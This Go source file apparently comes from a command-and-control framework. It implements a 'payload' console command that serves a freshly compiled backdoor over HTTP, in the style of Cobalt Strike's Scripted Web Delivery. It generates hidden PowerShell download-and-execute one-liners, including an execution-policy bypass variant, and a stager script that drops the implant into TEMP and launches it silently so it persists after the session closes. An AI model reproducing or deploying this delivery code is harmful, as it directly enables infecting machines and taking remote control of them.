package main

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/netip"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"xuantong/sdk/workersdk"
)

// payload 下载服务（CS Scripted Web Delivery 风格）。
//
// 功能范围只在**本监听器节点自身**：控制台执行 `payload <端口>` 后，节点在本地
// 开一个 HTTP 端口，把现场编译的常规后门载荷放在端口上，并返回一条与 Cobalt
// Strike「Scripted Web Delivery」同形的 PowerShell 上线指令：
//
//	powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://<host>:<port>/a'))"
//
// 设计约束：
//   - 不新增 RPC / 能力清单项 / master 改动：入口是既有的节点控制台（worker.console.exec），
//     属于节点运维面，不映射成对主机的业务操作；
//   - 载荷由本节点编译（复用 tcp.json 的 lateral.builder 编译配置），内嵌数据面
//     回连地址与 PSK，产物只驻留内存、不落盘；一次编译、多个端口共用；
//   - 支持**多个下载端口并存**：`payload list` 列出当前已开启的全部 HTTP 链接，
//     `payload stop [端口]` 关闭指定端口（不带端口即全部关闭）；
//   - HTTP 服务只在操作员显式执行命令后存在，端口不持久化（节点重启即消失），
//     避免无声暴露面；
//   - 不打印也不返回 PSK；请求日志只记来源 IP / 方法 / 路径。
const (
	// payloadUsage 是控制台命令 payload 的用法行。
	payloadUsage = "payload <端口> [--host <对外IP/域名>] [--bind <监听IP>] [--path <脚本路由>] [--allow <IP或CIDR,...>]" +
		" | payload list | payload status | payload stop [端口] | payload rebuild"

	// payloadDefaultBind 是下载服务缺省监听地址（目标机必须能从网络访问）。
	payloadDefaultBind = "0.0.0.0"
	// payloadDefaultScriptPath 是缺省上线脚本路由（与 CS 一致的 /a）。
	payloadDefaultScriptPath = "/a"
	// payloadMaxPathLen 是路由长度上限（路径只用来查表，不拼文件系统路径）。
	payloadMaxPathLen = 128

	// 下载服务的 HTTP 护栏：只有两个内存路由，不需要大请求体。
	payloadReadHeaderTimeout = 10 * time.Second
	payloadIdleTimeout       = 60 * time.Second
	payloadMaxHeaderBytes    = 64 << 10
)

// stagedPayload 是一次编译产物的内存快照（下载服务只从内存取字节）。
type stagedPayload struct {
	// filename 是编译产物文件名（Content-Disposition 与展示用）。
	filename string
	// data 是完整产物字节。
	data []byte
	// sha256 是产物摘要（hex）。
	sha256 string
	// sizeBytes 是产物字节数。
	sizeBytes int64
}

// payloadCompiler 编译下载服务要投放的载荷。
//
// 抽象成接口是为了让单元测试不依赖 Go 工具链与 beacon 源码树；
// 生产实现是 *payloadBuilder。
type payloadCompiler interface {
	buildStagerPayload(ctx context.Context) (*stagedPayload, error)
}

// stagerService 管理下载服务的生命周期。所有方法并发安全（控制台允许并发执行）。
type stagerService struct {
	mu       sync.Mutex
	compiler payloadCompiler
	// publicHost 是缺省的对外地址（由 listener_sdk.json 的 public_addr 推导）。
	publicHost string
	// logf 是节点日志回调（nil 表示不记）。
	logf func(format string, args ...any)

	// cached 是最近一次成功编译的载荷（跨端口复用；rebuild 会替换）。
	cached *stagedPayload
	// runs 是当前运行中的下载服务，按实际监听端口索引（支持多端口并存）。
	runs map[int]*stagerRun
}

// newStagerService 构造下载服务管理器（不绑定端口）。
func newStagerService(compiler payloadCompiler, publicHost string, logf func(format string, args ...any)) *stagerService {
	if logf == nil {
		logf = func(string, ...any) {}
	}
	return &stagerService{
		compiler:   compiler,
		publicHost: strings.TrimSpace(publicHost),
		logf:       logf,
		runs:       make(map[int]*stagerRun),
	}
}

// stagerOptions 是启动一次下载服务的参数。
type stagerOptions struct {
	port int
	bind string
	host string
	// psPath 是上线脚本路由（返回 PowerShell 下载执行脚本）。
	psPath string
	// payloadPath 是载荷下载路由；空表示每次启动随机生成。
	payloadPath string
	// allow 是允许下载的来源（IP 或 CIDR）；空表示不限制。
	allow []string
}

// stagerRun 是一次运行中的下载服务快照。
type stagerRun struct {
	port        int
	bind        string
	host        string // 对外地址主机部分
	psPath      string
	payloadPath string
	allow       []netip.Prefix
	// tempName 是目标机落盘用的临时文件名（每次启动随机，避免固定落地名）。
	tempName string
	// startedAt 是本轮服务的启动时间。
	startedAt time.Time
	// payload 是当前对外提供的载荷（rebuild 时原子替换）。
	payload atomic.Pointer[stagedPayload]
	// requests / lastRequest / lastRequestAt 是请求计数与最近一次请求摘要。
	requests      atomic.Uint64
	lastRequest   atomic.Value // string
	lastRequestAt atomic.Int64 // Unix 秒

	ln  net.Listener
	srv *http.Server
}

// stagerInfo 是控制台输出用的一次快照。
type stagerInfo struct {
	port          int
	bind          string
	host          string
	psPath        string
	payloadPath   string
	allow         []netip.Prefix
	payload       *stagedPayload
	startedAt     time.Time
	requests      uint64
	lastRequest   string
	lastRequestAt time.Time
}

// start 开放下载端口（或复用同端口/同参数的服务）并返回可复制的上线指令信息。
//
// 语义：
//   - 未编译过载荷则先编译（一次编译、所有端口复用）；
//   - **不同端口可以并存**：新端口不会关闭已有端口；
//   - 同一端口已存在且参数相同 → 幂等复用，避免误伤正在投递的链接；
//   - 同一端口但参数不同 → 替换该端口的服务（其余端口不受影响）；
//   - port=0 仅测试使用（绑定随机端口），控制台命令只接受 1-65535。
func (s *stagerService) start(ctx context.Context, opt stagerOptions) (*stagerInfo, error) {
	s.mu.Lock()
	defer s.mu.Unlock()

	if opt.port < 0 || opt.port > 65535 {
		return nil, fmt.Errorf("端口非法：%d（有效范围 1-65535）", opt.port)
	}
	bind := strings.TrimSpace(opt.bind)
	if bind == "" {
		bind = payloadDefaultBind
	}
	if err := validatePayloadBind(bind); err != nil {
		return nil, err
	}
	host := strings.TrimSpace(opt.host)
	if host == "" {
		host = s.publicHost
	}
	if host == "" {
		return nil, errors.New("没有可用的对外地址：请用 --host 指定目标机可达的 IP/域名（或配置 listener_sdk.json 的 public_addr）")
	}
	if err := validatePayloadHost(host); err != nil {
		return nil, err
	}
	psPath := strings.TrimSpace(opt.psPath)
	if psPath == "" {
		psPath = payloadDefaultScriptPath
	}
	if err := validatePayloadPath(psPath); err != nil {
		return nil, fmt.Errorf("脚本路由非法：%w", err)
	}
	payloadPath := strings.TrimSpace(opt.payloadPath)
	if payloadPath == "" {
		suffix, err := randomHex(8)
		if err != nil {
			return nil, fmt.Errorf("生成载荷路由失败：%w", err)
		}
		payloadPath = "/" + suffix + ".exe"
	}
	if err := validatePayloadPath(payloadPath); err != nil {
		return nil, fmt.Errorf("载荷路由非法：%w", err)
	}
	if psPath == payloadPath {
		return nil, errors.New("脚本路由与载荷路由不能相同")
	}
	allow, err := parseAllowPrefixes(opt.allow)
	if err != nil {
		return nil, err
	}

	// 同端口已存在且参数一致：幂等复用（操作员重复执行同一条命令不该换掉链接）。
	// 载荷路由是每次启动随机生成的，未显式指定时不参与等价比较。
	if opt.port != 0 {
		if old, ok := s.runs[opt.port]; ok &&
			sameStagerOptions(old, bind, host, psPath, allow) &&
			(strings.TrimSpace(opt.payloadPath) == "" || old.payloadPath == payloadPath) {
			info := old.snapshot()
			return &info, nil
		}
	}

	// 载荷编译一次后缓存：多个端口/换端口都不重复编译。编译失败直接返回可读原因，
	// 不占端口（调用方下次可以修正配置后重试）。
	payload := s.cached
	if payload == nil {
		payload, err = s.compiler.buildStagerPayload(ctx)
		if err != nil {
			return nil, fmt.Errorf("编译 payload 失败：%w", err)
		}
		s.cached = payload
	}

	// 同端口但参数不同：先关旧服务；其它端口保持不动。
	if opt.port != 0 {
		if old, ok := s.runs[opt.port]; ok {
			s.closePortLocked(old.port)
		}
	}

	addr := net.JoinHostPort(bind, strconv.Itoa(opt.port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return nil, fmt.Errorf("开放 payload 下载端口失败（%s）：%w", addr, err)
	}
	actualPort := opt.port
	if tcpAddr, ok := ln.Addr().(*net.TCPAddr); ok {
		actualPort = tcpAddr.Port
	}
	tempName, err := randomHex(6)
	if err != nil {
		_ = ln.Close()
		return nil, fmt.Errorf("生成落地文件名失败：%w", err)
	}
	run := &stagerRun{
		port:        actualPort,
		bind:        bind,
		host:        host,
		psPath:      psPath,
		payloadPath: payloadPath,
		allow:       allow,
		tempName:    "xt-" + tempName + ".exe",
		startedAt:   time.Now(),
	}
	run.payload.Store(payload)
	srv := &http.Server{
		Handler:           s.handler(run),
		ReadHeaderTimeout: payloadReadHeaderTimeout,
		IdleTimeout:       payloadIdleTimeout,
		MaxHeaderBytes:    payloadMaxHeaderBytes,
	}
	run.ln, run.srv = ln, srv
	s.runs[actualPort] = run
	go func() {
		if err := srv.Serve(ln); err != nil && !errors.Is(err, http.ErrServerClosed) {
			s.logf("payload 下载服务停止：%v", err)
		}
	}()
	s.logf("payload 下载服务已开放：%s（对外 %s，载荷 %s，sha256=%s，当前共 %d 个）",
		addr, run.baseURL(), payload.filename, payload.sha256, len(s.runs))
	info := run.snapshot()
	return &info, nil
}

// stop 关闭下载服务：port<=0 关闭全部，指定端口只关那一个；未启动时幂等成功。
func (s *stagerService) stop(port int) (string, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if len(s.runs) == 0 {
		return "payload 下载服务未启动（无需关闭）", nil
	}
	if port <= 0 {
		ports := s.portsLocked()
		for _, p := range ports {
			s.closePortLocked(p)
		}
		s.logf("payload 下载服务已全部关闭：%v", ports)
		return fmt.Sprintf("已关闭全部 payload 下载端口：%s", formatPortList(ports)), nil
	}
	if _, ok := s.runs[port]; !ok {
		return "", fmt.Errorf("端口 %d 没有运行中的 payload 下载服务（payload list 查看已开启的链接）", port)
	}
	s.closePortLocked(port)
	s.logf("payload 下载服务已关闭：端口 %d", port)
	return fmt.Sprintf("已关闭 payload 下载端口 %d（其余端口不受影响）", port), nil
}

// closePortLocked 关闭并移除指定端口的服务（调用方必须持有 s.mu）。
func (s *stagerService) closePortLocked(port int) {
	run, ok := s.runs[port]
	if !ok {
		return
	}
	delete(s.runs, port)
	if run.srv != nil {
		_ = run.srv.Close()
	}
	if run.ln != nil {
		_ = run.ln.Close()
	}
}

// portsLocked 返回按端口升序排列的当前端口列表（调用方必须持有 s.mu）。
func (s *stagerService) portsLocked() []int {
	ports := make([]int, 0, len(s.runs))
	for port := range s.runs {
		ports = append(ports, port)
	}
	sort.Ints(ports)
	return ports
}

// status 渲染全部运行中服务的详情。
func (s *stagerService) status() (string, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if len(s.runs) == 0 {
		return "payload 下载服务未启动。\n用法：" + payloadUsage, nil
	}
	ports := s.portsLocked()
	var b strings.Builder
	fmt.Fprintf(&b, "payload 下载服务运行中（共 %d 个）\n", len(ports))
	for _, port := range ports {
		info := s.runs[port].snapshot()
		b.WriteString(info.statusBlock())
	}
	return b.String(), nil
}

// list 列出当前已开启的全部 HTTP 链接（每个端口一段：对外 URL、路由、指令等）。
func (s *stagerService) list() (string, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if len(s.runs) == 0 {
		return "当前没有已开启的 payload 下载服务。\n用 payload <端口> 开放一个（例如 payload 18080）。", nil
	}
	ports := s.portsLocked()
	var b strings.Builder
	fmt.Fprintf(&b, "已开启的 payload 下载服务（共 %d 个）：\n", len(ports))
	for i, port := range ports {
		info := s.runs[port].snapshot()
		fmt.Fprintf(&b, "[%d] 端口 %d  监听 %s  对外 %s\n",
			i+1, info.port, net.JoinHostPort(info.bind, strconv.Itoa(info.port)), info.baseURL())
		payload := info.payload
		fmt.Fprintf(&b, "    载荷 %s（%s，sha256=%s）\n",
			payload.filename, formatSize(payload.sizeBytes), payload.sha256)
		fmt.Fprintf(&b, "    路由 %s（上线脚本）→ %s（载荷）  来源限制：%s\n",
			info.psPath, info.payloadPath, info.allowText())
		fmt.Fprintf(&b, "    启动 %s（已运行 %s）  请求 %d\n",
			info.startedAt.Format("2006-01-02 15:04:05"),
			time.Since(info.startedAt).Truncate(time.Second), info.requests)
		fmt.Fprintf(&b, "    上线指令：%s\n", info.launcher())
	}
	b.WriteString("\n关闭单个：payload stop <端口>  |  关闭全部：payload stop\n")
	return b.String(), nil
}

// rebuild 强制重新编译载荷；所有运行中服务立即热替换（路由不变）。
func (s *stagerService) rebuild(ctx context.Context) (string, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	payload, err := s.compiler.buildStagerPayload(ctx)
	if err != nil {
		return "", fmt.Errorf("重新编译 payload 失败：%w", err)
	}
	s.cached = payload
	for _, run := range s.runs {
		run.payload.Store(payload)
	}
	s.logf("payload 已重新编译：%s（%d 字节，sha256=%s，热替换 %d 个服务）",
		payload.filename, payload.sizeBytes, payload.sha256, len(s.runs))
	return fmt.Sprintf("payload 已重新编译：%s（%s，sha256=%s），已热替换 %d 个下载服务",
		payload.filename, formatSize(payload.sizeBytes), payload.sha256, len(s.runs)), nil
}

// handler 返回下载服务的 HTTP 处理器：只有「上线脚本」与「载荷」两个内存路由。
func (s *stagerService) handler(run *stagerRun) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		run.requests.Add(1)
		run.lastRequest.Store(fmt.Sprintf("%s %s %s", remoteIP(r.RemoteAddr), r.Method, r.URL.Path))
		run.lastRequestAt.Store(time.Now().Unix())
		if !run.allowed(r.RemoteAddr) {
			s.logf("payload 下载被拒（来源不在白名单）：%s %s", remoteIP(r.RemoteAddr), r.URL.Path)
			http.Error(w, "Forbidden", http.StatusForbidden)
			return
		}
		if r.Method != http.MethodGet {
			w.Header().Set("Allow", "GET")
			http.Error(w, "Method Not Allowed", http.StatusMethodNotAllowed)
			return
		}
		switch r.URL.Path {
		case run.psPath:
			script := run.psScript()
			w.Header().Set("Content-Type", "text/plain; charset=utf-8")
			w.Header().Set("Cache-Control", "no-store")
			w.Header().Set("Content-Length", strconv.Itoa(len(script)))
			_, _ = io.WriteString(w, script)
			s.logf("payload 上线脚本已下发：%s", remoteIP(r.RemoteAddr))
		case run.payloadPath:
			payload := run.payload.Load()
			if payload == nil {
				http.Error(w, "Not Found", http.StatusNotFound)
				return
			}
			w.Header().Set("Content-Type", "application/octet-stream")
			w.Header().Set("Content-Disposition", `attachment; filename="`+payload.filename+`"`)
			w.Header().Set("Cache-Control", "no-store")
			w.Header().Set("Content-Length", strconv.Itoa(len(payload.data)))
			_, _ = w.Write(payload.data)
			s.logf("payload 已下载：%s（%d 字节）", remoteIP(r.RemoteAddr), len(payload.data))
		default:
			http.NotFound(w, r)
		}
	}
}

// sameStagerOptions 判断一个已运行服务是否与本次启动参数等价（幂等复用）。
//
// 载荷路由（payloadPath）每次启动随机生成，不参与比较；只有调用方显式指定了
// payloadPath（测试/内部使用）时才需要额外比对，由调用方判断。
func sameStagerOptions(run *stagerRun, bind, host, psPath string, allow []netip.Prefix) bool {
	return run.bind == bind && run.host == host && run.psPath == psPath &&
		prefixesEqual(run.allow, allow)
}

// prefixesEqual 比较两个来源白名单是否等价。
func prefixesEqual(a, b []netip.Prefix) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// snapshot 取一份运行态快照。
func (r *stagerRun) snapshot() stagerInfo {
	info := stagerInfo{
		port:        r.port,
		bind:        r.bind,
		host:        r.host,
		psPath:      r.psPath,
		payloadPath: r.payloadPath,
		allow:       append([]netip.Prefix(nil), r.allow...),
		payload:     r.payload.Load(),
		startedAt:   r.startedAt,
		requests:    r.requests.Load(),
	}
	if v, ok := r.lastRequest.Load().(string); ok {
		info.lastRequest = v
	}
	if ts := r.lastRequestAt.Load(); ts > 0 {
		info.lastRequestAt = time.Unix(ts, 0)
	}
	return info
}

// allowed 判断来源地址是否在白名单内（白名单为空表示不限制）。
func (r *stagerRun) allowed(remoteAddr string) bool {
	if len(r.allow) == 0 {
		return true
	}
	host, _, err := net.SplitHostPort(remoteAddr)
	if err != nil {
		return false
	}
	addr, err := netip.ParseAddr(host)
	if err != nil {
		return false
	}
	addr = addr.Unmap()
	for _, prefix := range r.allow {
		if prefix.Contains(addr) {
			return true
		}
	}
	return false
}

// baseURL 返回对外基地址。
func (r *stagerRun) baseURL() string {
	return "http://" + net.JoinHostPort(r.host, strconv.Itoa(r.port))
}

// scriptURL 返回上线脚本 URL。
func (r *stagerRun) scriptURL() string { return r.baseURL() + r.psPath }

// payloadURL 返回载荷 URL。
func (r *stagerRun) payloadURL() string { return r.baseURL() + r.payloadPath }

// psScript 返回目标机执行的 PowerShell 上线脚本（单行，兼容 PowerShell 2.0/Win7）。
//
// 为什么是「下载到临时目录再起进程」而不是内存执行：本后门是编译型可执行文件，
// 没有 shellcode 形态；与 CS 一样，下载服务的引导脚本只负责把载荷取回并拉起。
//
// 拉起方式用 `cmd /c start /b <文件名>` 而不是 `Start-Process`：
//   - `start /b` 不新开窗口，载荷附着在 `-w hidden` 的隐藏控制台上；
//   - 实测在「非交互 SSH 会话里执行、会话随即关闭」的场景，Start-Process 拉起的
//     子进程会随会话进程树回收，start /b 的载荷能继续存活（实机 Win7 验证）；
//   - 目标机文件名固定为随机 hex（无空格），用 Leaf 拼命令避免路径空格问题。
func (r *stagerRun) psScript() string {
	// PowerShell 2.0 兼容：New-Object Net.WebClient / DownloadFile / Split-Path 均可用。
	return fmt.Sprintf(
		"$ErrorActionPreference='SilentlyContinue';$p=Join-Path $env:TEMP '%s';"+
			"(New-Object Net.WebClient).DownloadFile('%s',$p);"+
			"Set-Location $env:TEMP;$c='start /b '+(Split-Path $p -Leaf);cmd /c $c",
		r.tempName, r.payloadURL())
}

// launcher 返回 CS Scripted Web Delivery 同形的 PowerShell 上线指令。
func (r *stagerRun) launcher() string {
	return fmt.Sprintf(
		`powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('%s'))"`,
		r.scriptURL())
}

// launcherBypass 返回显式带执行策略绕过的变体（目标机 ExecutionPolicy 受限时可读性更好）。
func (r *stagerRun) launcherBypass() string {
	return fmt.Sprintf(
		`powershell -nop -w hidden -exec bypass -c "IEX ((new-object net.webclient).downloadstring('%s'))"`,
		r.scriptURL())
}

// baseURL 返回对外基地址。
func (i *stagerInfo) baseURL() string {
	return "http://" + net.JoinHostPort(i.host, strconv.Itoa(i.port))
}

// scriptURL 返回上线脚本 URL。
func (i *stagerInfo) scriptURL() string { return i.baseURL() + i.psPath }

// payloadURL 返回载荷 URL。
func (i *stagerInfo) payloadURL() string { return i.baseURL() + i.payloadPath }

// allowText 返回来源限制的人读文本。
func (i *stagerInfo) allowText() string {
	if len(i.allow) == 0 {
		return "无（任意可达主机均可下载）"
	}
	allowed := make([]string, 0, len(i.allow))
	for _, prefix := range i.allow {
		allowed = append(allowed, prefix.String())
	}
	return "仅 " + strings.Join(allowed, ", ")
}

// launcher 返回 CS Scripted Web Delivery 同形的 PowerShell 上线指令。
func (i *stagerInfo) launcher() string {
	return fmt.Sprintf(
		`powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('%s'))"`,
		i.scriptURL())
}

// launcherBypass 返回显式带执行策略绕过的变体。
func (i *stagerInfo) launcherBypass() string {
	return fmt.Sprintf(
		`powershell -nop -w hidden -exec bypass -c "IEX ((new-object net.webclient).downloadstring('%s'))"`,
		i.scriptURL())
}

// report 渲染「端口已开放」的完整控制台输出。
func (i *stagerInfo) report() string {
	var b strings.Builder
	fmt.Fprintf(&b, "[+] payload 下载端口已开放：%s（监听 %s）\n",
		i.baseURL(), net.JoinHostPort(i.bind, strconv.Itoa(i.port)))
	fmt.Fprintf(&b, "[+] 载荷：%s（%s，sha256=%s）\n",
		i.payload.filename, formatSize(i.payload.sizeBytes), i.payload.sha256)
	fmt.Fprintf(&b, "[+] 路由：%s（上线脚本）→ %s（载荷）\n", i.psPath, i.payloadPath)
	if len(i.allow) == 0 {
		b.WriteString("[+] 来源限制：无（任意可达主机均可下载；用完执行 payload stop <端口> 关闭）\n")
	} else {
		fmt.Fprintf(&b, "[+] 来源限制：仅 %s\n", strings.TrimPrefix(i.allowText(), "仅 "))
	}
	b.WriteString("\nPowerShell 上线指令（CS 风格，复制到目标执行）：\n")
	b.WriteString(i.launcher() + "\n")
	b.WriteString("\nPowerShell 上线指令（显式 -exec bypass）：\n")
	b.WriteString(i.launcherBypass() + "\n")
	b.WriteString("\n[i] 已开启的链接：payload list  |  关闭本端口：payload stop <端口>  |  重新编译：payload rebuild\n")
	return b.String()
}

// statusBlock 渲染单个服务的详情块（status 命令用）。
func (i *stagerInfo) statusBlock() string {
	var b strings.Builder
	fmt.Fprintf(&b, "\n[端口 %d]\n", i.port)
	fmt.Fprintf(&b, "  监听：%s（对外 %s）\n", net.JoinHostPort(i.bind, strconv.Itoa(i.port)), i.baseURL())
	fmt.Fprintf(&b, "  路由：%s（上线脚本）→ %s（载荷）\n", i.psPath, i.payloadPath)
	if i.payload != nil {
		fmt.Fprintf(&b, "  载荷：%s（%s，sha256=%s）\n",
			i.payload.filename, formatSize(i.payload.sizeBytes), i.payload.sha256)
	}
	fmt.Fprintf(&b, "  来源限制：%s\n", i.allowText())
	now := time.Now()
	fmt.Fprintf(&b, "  启动时间：%s（已运行 %s）\n",
		i.startedAt.Format("2006-01-02 15:04:05"), now.Sub(i.startedAt).Truncate(time.Second))
	last := "-"
	if !i.lastRequestAt.IsZero() {
		last = fmt.Sprintf("%s %s", i.lastRequestAt.Format("15:04:05"), i.lastRequest)
	}
	fmt.Fprintf(&b, "  请求计数：%d（最近：%s）\n", i.requests, last)
	fmt.Fprintf(&b, "  上线指令：%s\n", i.launcher())
	return b.String()
}

// consolePayload 是控制台命令 payload 的入口。
func (s *service) consolePayload(ctx context.Context, args []string) (string, error) {
	if s.stager == nil {
		return "", errors.New("payload 下载服务不可用：节点未装配载荷编译器")
	}
	if len(args) == 0 {
		return "", errors.New("用法：" + payloadUsage)
	}
	switch strings.ToLower(strings.TrimSpace(args[0])) {
	case "list":
		if len(args) != 1 {
			return "", errors.New("用法：payload list")
		}
		return s.stager.list()
	case "status":
		if len(args) != 1 {
			return "", errors.New("用法：payload status")
		}
		return s.stager.status()
	case "stop":
		if len(args) == 1 {
			return s.stager.stop(0)
		}
		if len(args) != 2 {
			return "", errors.New("用法：payload stop [端口]")
		}
		port, err := parsePayloadPort(args[1])
		if err != nil {
			return "", fmt.Errorf("端口非法：%v", err)
		}
		return s.stager.stop(port)
	case "rebuild":
		if len(args) != 1 {
			return "", errors.New("用法：payload rebuild")
		}
		return s.stager.rebuild(ctx)
	case "help":
		return "", errors.New("用法：" + payloadUsage)
	}
	opt, err := parsePayloadOptions(args)
	if err != nil {
		return "", err
	}
	info, err := s.stager.start(ctx, opt)
	if err != nil {
		return "", err
	}
	return info.report(), nil
}

// parsePayloadOptions 解析 `payload <端口> [--flag 值 ...]`。
func parsePayloadOptions(args []string) (stagerOptions, error) {
	opt := stagerOptions{bind: payloadDefaultBind}
	if len(args) == 0 {
		return opt, errors.New("用法：" + payloadUsage)
	}
	port, err := parsePayloadPort(args[0])
	if err != nil {
		return opt, fmt.Errorf("端口非法：%q（有效范围 1-65535）", args[0])
	}
	opt.port = port
	for i := 1; i < len(args); i++ {
		arg := args[i]
		key, value, hasValue := strings.Cut(arg, "=")
		switch key {
		case "--host", "--bind", "--path", "--allow":
			if !hasValue {
				if i+1 >= len(args) {
					return opt, fmt.Errorf("%s 缺少取值（用法：%s）", key, payloadUsage)
				}
				i++
				value = args[i]
			}
			switch key {
			case "--host":
				opt.host = value
			case "--bind":
				opt.bind = value
			case "--path":
				opt.psPath = value
			case "--allow":
				for _, item := range strings.Split(value, ",") {
					item = strings.TrimSpace(item)
					if item == "" {
						return opt, errors.New("--allow 的取值不能为空（IP 或 CIDR，多个用逗号分隔）")
					}
					opt.allow = append(opt.allow, item)
				}
			}
		default:
			return opt, fmt.Errorf("未知参数：%s（用法：%s）", arg, payloadUsage)
		}
	}
	return opt, nil
}

// parsePayloadPort 解析端口参数（1-65535）。
func parsePayloadPort(raw string) (int, error) {
	port, err := strconv.Atoi(strings.TrimSpace(raw))
	if err != nil || port < 1 || port > 65535 {
		return 0, fmt.Errorf("%q 不是合法端口（有效范围 1-65535）", raw)
	}
	return port, nil
}

// validatePayloadBind 校验下载服务监听地址（必须是 IP）。
func validatePayloadBind(bind string) error {
	if net.ParseIP(strings.TrimSpace(bind)) == nil {
		return fmt.Errorf("监听地址非法：%q（必须是 IP，缺省 %s）", bind, payloadDefaultBind)
	}
	return nil
}

// validatePayloadHost 校验对外地址（IP 或 DNS 名，不带端口/协议）。
func validatePayloadHost(host string) error {
	host = strings.TrimSpace(host)
	if host == "" {
		return errors.New("对外地址不能为空")
	}
	if strings.ContainsAny(host, " \t\r\n/\\\"'") {
		return fmt.Errorf("对外地址非法：%q", host)
	}
	if _, _, err := net.SplitHostPort(host); err == nil {
		return fmt.Errorf("对外地址不能带端口：%q（端口由命令第一个参数指定）", host)
	}
	if net.ParseIP(host) != nil {
		return nil
	}
	if len(host) > 253 {
		return fmt.Errorf("对外地址过长：%d 字符", len(host))
	}
	for _, r := range host {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9',
			r == '.', r == '-', r == '_':
		default:
			return fmt.Errorf("对外地址含非法字符：%q", host)
		}
	}
	return nil
}

// validatePayloadPath 校验路由：只能是被查表匹配的字面路径，不拼文件系统路径。
func validatePayloadPath(path string) error {
	if !strings.HasPrefix(path, "/") || path == "/" {
		return errors.New("路由必须以 / 开头且不能只有 /")
	}
	if len(path) > payloadMaxPathLen {
		return fmt.Errorf("路由过长（上限 %d 字符）", payloadMaxPathLen)
	}
	if strings.Contains(path, "..") {
		return errors.New("路由不能包含 ..")
	}
	for _, r := range path {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9',
			r == '/', r == '.', r == '-', r == '_':
		default:
			return fmt.Errorf("路由含非法字符：%q", string(r))
		}
	}
	return nil
}

// parseAllowPrefixes 解析来源白名单：单个 IP 按 /32（IPv4）或 /128（IPv6）处理。
func parseAllowPrefixes(entries []string) ([]netip.Prefix, error) {
	if len(entries) == 0 {
		return nil, nil
	}
	out := make([]netip.Prefix, 0, len(entries))
	for _, entry := range entries {
		entry = strings.TrimSpace(entry)
		if entry == "" {
			continue
		}
		if strings.Contains(entry, "/") {
			prefix, err := netip.ParsePrefix(entry)
			if err != nil {
				return nil, fmt.Errorf("来源白名单非法：%q（应为 IP 或 CIDR）", entry)
			}
			out = append(out, normalizePrefix(prefix))
			continue
		}
		addr, err := netip.ParseAddr(entry)
		if err != nil {
			return nil, fmt.Errorf("来源白名单非法：%q（应为 IP 或 CIDR）", entry)
		}
		out = append(out, normalizePrefix(netip.PrefixFrom(addr, addr.BitLen())))
	}
	return out, nil
}

// normalizePrefix 把 IPv4-mapped IPv6 前缀归一成纯 IPv4，保证与对端地址可比。
func normalizePrefix(prefix netip.Prefix) netip.Prefix {
	if prefix.Addr().Is4In6() {
		bits := prefix.Bits() - 96
		if bits < 0 {
			bits = 0
		}
		return netip.PrefixFrom(prefix.Addr().Unmap(), bits)
	}
	return prefix
}

// randomHex 返回 n 字节的随机 hex 串。
func randomHex(n int) (string, error) {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	return hex.EncodeToString(buf), nil
}

// remoteIP 从 RemoteAddr 里取 IP 文本（取不到时原样返回）。
func remoteIP(remoteAddr string) string {
	host, _, err := net.SplitHostPort(remoteAddr)
	if err != nil {
		return remoteAddr
	}
	return host
}

// formatPortList 把端口列表格式化成「18080, 18081」。
func formatPortList(ports []int) string {
	items := make([]string, 0, len(ports))
	for _, port := range ports {
		items = append(items, strconv.Itoa(port))
	}
	return strings.Join(items, ", ")
}

// payloadConsoleCommand 构造控制台注册项（供 ConsoleCommands 使用）。
func payloadConsoleCommand(s *service) workersdk.ConsoleCommand {
	return workersdk.ConsoleCommand{
		Name:    "payload",
		Summary: "开放 payload 下载端口并返回 PowerShell 上线指令（payload list 列出已开启链接）",
		Usage:   payloadUsage,
		Run:     s.consolePayload,
	}
}
